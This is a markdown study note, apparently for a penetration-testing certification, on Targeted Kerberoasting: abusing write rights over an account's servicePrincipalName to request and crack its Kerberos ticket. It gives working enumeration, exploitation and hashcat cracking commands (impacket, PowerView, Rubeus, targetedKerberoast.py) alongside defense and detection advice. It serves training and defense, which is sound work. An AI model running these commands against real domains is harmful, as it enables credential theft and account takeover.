---
titulo: "Targeted Kerberoasting: abusing WriteSPN to kerberoast any account"
tipo: técnica
certificacion: CPTS
area: Active Directory
fase: Credenciales
fecha: 2026-12-24
resumen: "Targeted Kerberoasting: with write access to another account's SPN (WriteSPN, GenericWrite, GenericAll) you make it kerberoastable without touching its password, crack its TGS offline and clean up. Why it works, enumeration, exploitation and defense."
tags: [Active Directory, Kerberos, Kerberoasting, Credenciales]
---


Classic **Kerberoasting** takes advantage of the fact that any domain user can request a service ticket (**TGS**) for an account with an **SPN** (*Service Principal Name*), and that this ticket is encrypted with the service account's key. If the password is weak, it is cracked offline. The limit is obvious: it only works against accounts that **already have** an SPN.

**Targeted Kerberoasting** removes that limit. If you have permission to **write the `servicePrincipalName` attribute** of another account, you set a fake SPN on it yourself, kerberoast it, and then delete the SPN. You turn any account you have that right over into "kerberoastable" —**without touching its password**—, which is far stealthier than resetting it.

## Kerberoasting in one paragraph

When you request a TGS for an SPN, the KDC returns a ticket whose service part is encrypted with the **long-term key** of the account owning the SPN (RC4 = its NT hash, or AES). The KDC does not check whether you will actually use the service, so any authenticated user can request the ticket and take it away to crack offline. Having an SPN is the **only** requirement to be roastable.

## The twist: writing the SPN

If an account does **not** have an SPN but you can **write its `servicePrincipalName` attribute**, the attack is:

1. Set any SPN on it (the value doesn't matter, it just has to follow the `service/host` format).
2. Request its TGS: it is now roastable.
3. Crack the hash offline.
4. **Delete the SPN** you set, to leave it as it was.

## What rights allow it

Any of these over the target account works, because all of them include writing the SPN:

- **GenericAll** (full control)
- **GenericWrite**
- **WriteProperty** over `servicePrincipalName`
- **WriteSPN** / **Validated-SPN** (the SPN-writing *self*)

## Enumeration

In **BloodHound**, the **WriteSPN** edge (or GenericWrite/GenericAll) from an account you control toward another is the signal. To confirm it by hand:

**From Linux** (impacket's `dacledit.py`):

```bash
impacket-dacledit -action read -principal <user> -target <target> -dc-ip 10.10.10.10 domain.local/<user>:'<password>'
```

Look for `WriteProperty` with *Object type* `Validated-SPN` (or GenericWrite/GenericAll).

**From Windows** (PowerView):

```powershell
$sid = (Get-DomainUser -Identity <user>).objectsid
Get-DomainObjectAcl -Identity <target> -ResolveGUIDs | ?{$_.SecurityIdentifier -eq $sid}
```

## Exploitation

**From Linux — all in one command** with [targetedKerberoast.py](https://github.com/ShutdownRepo/targetedKerberoast): it sets the SPN, pulls the hash and deletes it automatically.

```bash
python3 targetedKerberoast.py -d domain.local -u <user> -p '<password>' --request-user <target> --dc-ip 10.10.10.10 -o target.hash
```

Useful options: `-H :<hash>` or `-k` (ccache) instead of `-p`; `-D <domain>` to kerberoast **across a trust**.

**From Windows — semi-manual** with PowerView. Important: **delete the SPN when done**.

```powershell
# 1. Set a fake SPN
Set-DomainObject -Identity <target> -Set @{serviceprincipalname='notahacker/LEGIT'} -Verbose
# 2a. Pull the TGS with Rubeus...
.\Rubeus.exe kerberoast /user:<target> /nowrap
# 2b. ...or with PowerView only
$t = Get-DomainUser <target> | Get-DomainSPNTicket
$t | Select-Object -ExpandProperty Hash
# 3. Delete the SPN
Set-DomainObject -Identity <target> -Clear serviceprincipalname -Verbose
```

**Crack** the hash (RC4/etype 23 → mode 13100):

```bash
hashcat -m 13100 target.hash /usr/share/wordlists/rockyou.txt
```

## Common mistakes

- **Leaving the SPN set**: it is a directory change that won't necessarily revert by itself. Delete it (step 3) or let `targetedKerberoast.py` do it for you.
- **The account only supports AES**: then the TGS doesn't come in RC4 (etype 23) but in AES (etype 18), and the hashcat mode is **19700**, not 13100. Slower to crack.
- **`KRB_AP_ERR_SKEW`**: clock out of sync with the DC. `sudo ntpdate 10.10.10.10`.
- **Invalid SPN format**: it must be `service/host` (e.g. `notahacker/LEGIT`); an arbitrary value without a slash may fail.

## Defense and detection

- **Strong passwords on service accounts** (25+ characters) or, better, **gMSA/MSA**, whose keys are long and rotate automatically: a TGS that can't be cracked makes the attack useless.
- **Domain Admins without an SPN**: a highly privileged account with an SPN is the dream target; make sure it doesn't have one.
- **Watch 4769 events** (TGS requested), especially with **RC4 encryption (`0x17`)**: a spike from a single account smells like Kerberoasting.
- **Audit writes to `servicePrincipalName`**: the targeted variant leaves a very characteristic trail — an SPN that appears and, seconds later, disappears from an account that never had one. With directory change auditing on that attribute, it is detectable.

## References

- Sean Metcalf (ADSecurity): [Cracking Kerberos TGS Tickets Using Kerberoast](https://adsecurity.org/?p=2293).
- The Hacker Recipes: [Kerberoast](https://www.thehacker.recipes/ad/movement/kerberos/kerberoast).
- [ShutdownRepo/targetedKerberoast](https://github.com/ShutdownRepo/targetedKerberoast) and [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus), the tools in the examples.
- HTB Academy: [Active Directory Enumeration & Attacks](https://academy.hackthebox.com/course/preview/active-directory-enumeration--attacks) module.
